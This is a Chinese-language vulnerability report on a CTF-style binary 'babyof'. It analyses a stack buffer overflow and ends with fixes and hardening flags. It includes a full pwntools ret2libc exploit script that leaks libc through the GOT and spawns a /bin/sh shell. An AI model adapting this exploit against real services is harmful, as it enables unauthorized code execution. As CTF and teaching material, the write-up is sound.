# babyof 二进制漏洞分析报告

## 1. 执行摘要

| 项目 | 值 |
|------|-----|
| **目标程序** | babyof |
| **架构** | x86-64 (AMD64) |
| **文件大小** | 6,176 bytes |
| **发现漏洞** | 1 个 |
| **高危漏洞** | 1 个 (Critical) |
| **漏洞状态** | 已验证，可利用 |

## 2. 漏洞统计

| 等级 | 数量 | 类型 |
|------|------|------|
| Critical | 1 | 栈缓冲区溢出 |
| High | 0 | - |
| Medium | 0 | - |
| Low | 0 | - |

## 3. 漏洞详情

### [C-01] 栈缓冲区溢出漏洞

#### 基本信息

| 属性 | 值 |
|------|-----|
| **漏洞ID** | VULN-001 |
| **类型** | Stack Buffer Overflow |
| **CWE** | CWE-121 |
| **CVSS** | 9.8 (Critical) |
| **危险函数** | read() |
| **函数地址** | 0x400632 |

#### 漏洞代码分析

```c
// 伪代码还原
void vuln_func() {
    char buffer[0x40];  // 64 字节栈缓冲区

    puts("Do you know how to do buffer overflow?");

    read(0, buffer, 0x100);  // 读取 256 字节 -> 溢出!

    puts("I hope you win");
}
```

#### 汇编分析

```asm
400632: push   %rbp
400633: mov    %rsp,%rbp
400636: sub    $0x40,%rsp           ; 分配 64 字节栈空间
40063a: lea    0x127(%rip),%rdi     ; "Do you know..."
400641: call   400520 <puts@plt>
400646: lea    -0x40(%rbp),%rax     ; buffer = rbp - 0x40
40064a: mov    $0x100,%edx          ; 读取 256 字节 !!!
40064f: mov    %rax,%rsi
400652: mov    $0x0,%edi
400657: call   400530 <read@plt>    ; read(0, buffer, 0x100)
40065c: lea    0x12c(%rip),%rdi     ; "I hope you win"
400663: call   400520 <puts@plt>
400668: nop
400669: leave
40066a: ret
```

#### 溢出分析

| 项目 | 值 |
|------|-----|
| 缓冲区大小 | 0x40 (64 字节) |
| 读取大小 | 0x100 (256 字节) |
| 溢出量 | 192 字节 |
| 可覆盖内容 | saved RBP + Return Address + 更多栈数据 |

#### 安全保护状态

| 保护 | 状态 | 影响 |
|------|------|------|
| NX (堆栈不可执行) | ✅ 启用 | 需使用 ROP |
| PIE (位置无关) | ❌ 未启用 | 代码地址固定 |
| Canary (栈保护) | ❌ 未启用 | 无检查，可直接溢出 |
| RELRO | Partial | GOT 可写 |

## 4. 利用分析

### 关键 Gadgets

| Gadget | 地址 | 指令 | 用途 |
|--------|------|------|------|
| `pop rdi; ret` | 0x400743 | `5f c3` | 设置第一个参数 |
| `ret` | 0x400506 | `c3` | 栈对齐 |

### 利用策略: ret2libc

```
Stage 1: 泄露 libc 地址
┌─────────────────────────────────────────────────────────────┐
│ payload = 'a' * 72 + pop_rdi + puts_got + puts_plt + main │
│                                                             │
│ 执行流程:                                                   │
│ 1. pop rdi; ret → rdi = puts@GOT                          │
│ 2. puts@PLT → 输出 puts 实际地址                           │
│ 3. 返回 main → 重新执行漏洞函数                            │
└─────────────────────────────────────────────────────────────┘

Stage 2: getshell
┌─────────────────────────────────────────────────────────────┐
│ payload = 'a' * 72 + ret + pop_rdi + bin_sh + system       │
│                                                             │
│ 执行流程:                                                   │
│ 1. ret → 栈对齐 (system 需要 16 字节对齐)                  │
│ 2. pop rdi; ret → rdi = "/bin/sh"                         │
│ 3. system → 执行 system("/bin/sh") → 获取 shell           │
└─────────────────────────────────────────────────────────────┘
```

### Payload 结构

**Stage 1 - 泄露地址:**
```
+------------------+--------+--------+--------+--------+
| padding (72字节) | pop_rdi|puts_got|puts_plt| main   |
+------------------+--------+--------+--------+--------+
        72           8        8        8        8
```

**Stage 2 - 获取 Shell:**
```
+------------------+-----+--------+--------+--------+
| padding (72字节) | ret| pop_rdi| bin_sh | system |
+------------------+-----+--------+--------+--------+
        72          8      8        8        8
```

## 5. PoC / Exploit

### Exploit 脚本

文件: `exp.py`

```python
#!/usr/bin/env python3
from pwn import *

context(os='linux', arch='amd64', log_level='debug')

# 连接
p = process('./babyof')  # 或 remote(...)

# 关键地址
ret_add = 0x400506
pop_rdi = 0x400743
main_add = 0x400632
puts_got = 0x601018
puts_plt = 0x400520

# Stage 1: 泄露 libc
payload1 = b'a' * (0x40 + 8)
payload1 += p64(pop_rdi) + p64(puts_got)
payload1 += p64(puts_plt) + p64(main_add)

p.sendlineafter(b'overflow?\n', payload1)
puts_addr = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))

# 计算 libc base
libc_base = puts_addr - 0x080aa0
system_add = libc_base + 0x04f550
bin_sh_add = libc_base + 0x1b3e1a

# Stage 2: getshell
payload2 = b'a' * (0x40 + 8)
payload2 += p64(ret_add) + p64(pop_rdi)
payload2 += p64(bin_sh_add) + p64(system_add)

p.sendlineafter(b'overflow?\n', payload2)
p.interactive()
```

### 验证步骤

```bash
# 1. 本地测试
python3 exp.py

# 2. 远程利用
python3 exp.py remote
```

## 6. 影响评估

| 维度 | 影响 | 说明 |
|------|------|------|
| **机密性** | 高 | 可读取任意内存内容 |
| **完整性** | 高 | 可执行任意代码 |
| **可用性** | 高 | 可导致服务崩溃 |

## 7. 修复建议

### 立即修复

1. **限制读取长度**: 使用 `read(0, buffer, sizeof(buffer))` 替代硬编码长度
2. **添加栈保护**: 编译时启用 `-fstack-protector-strong`
3. **启用 PIE**: 编译时添加 `-pie -fPIE`
4. **启用 Full RELRO**: 链接时添加 `-Wl,-z,relro,-z,now`

### 代码修复示例

```c
// 修复前
void vuln_func() {
    char buffer[0x40];
    read(0, buffer, 0x100);  // 危险!
}

// 修复后
void vuln_func() {
    char buffer[0x40];
    ssize_t n = read(0, buffer, sizeof(buffer) - 1);  // 安全
    if (n > 0) buffer[n] = '\0';
}
```

### 编译选项

```bash
# 安全编译选项
gcc -o babyof_safe babyof.c \
    -fstack-protector-strong \
    -pie -fPIE \
    -Wl,-z,relro,-z,now \
    -D_FORTIFY_SOURCE=2
```

## 8. 参考资料

- [CWE-121: Stack-based Buffer Overflow](https://cwe.mitre.org/data/definitions/121.html)
- [OWASP: Buffer Overflow](https://owasp.org/www-community/vulnerabilities/Buffer_Overflow)
- [ROPgadget Tool](https://github.com/JonathanSalwan/ROPgadget)
- [pwntools Documentation](https://docs.pwntools.com/)

## 9. 附录

### 文件清单

| 文件 | 说明 |
|------|------|
| `babyof` | 目标二进制文件 |
| `exp.py` | 利用脚本 |
| `vuln/babyof_vuln_001.json` | 漏洞详情 (JSON) |
| `vuln/babyof_result.jsonl` | 漏洞列表 (JSONL) |
| `vuln/babyof_report.md` | 本报告 |

### 分析时间

- 分析日期: 2026-05-10
- 分析工具: objdump, readelf, pwntools
